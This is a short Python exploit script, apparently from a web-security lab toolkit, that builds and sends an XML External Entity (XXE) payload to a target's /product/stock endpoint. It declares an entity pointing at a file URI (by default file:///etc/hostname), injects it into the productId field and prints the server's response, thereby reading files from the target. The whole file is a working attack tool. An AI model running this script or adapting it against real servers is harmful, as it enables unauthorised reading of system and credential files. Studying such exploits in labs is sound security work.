#!/usr/bin/env python3
import argparse

from ..client import base_parser
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/product/stock")
    ap.add_argument("--file", default="file:///etc/hostname")
    ap.add_argument("--body", default=vectors.XML)
    ap.add_argument("--tag", default="productId")
    args = ap.parse_args()
    body = vectors.doctype(vectors.set_tag(args.body, args.tag, "&xxe;"), vectors.ENTITY.format(uri=args.file))
    print(vectors.send(args.url, args.path, body, session=args.session))


if __name__ == "__main__":
    main()
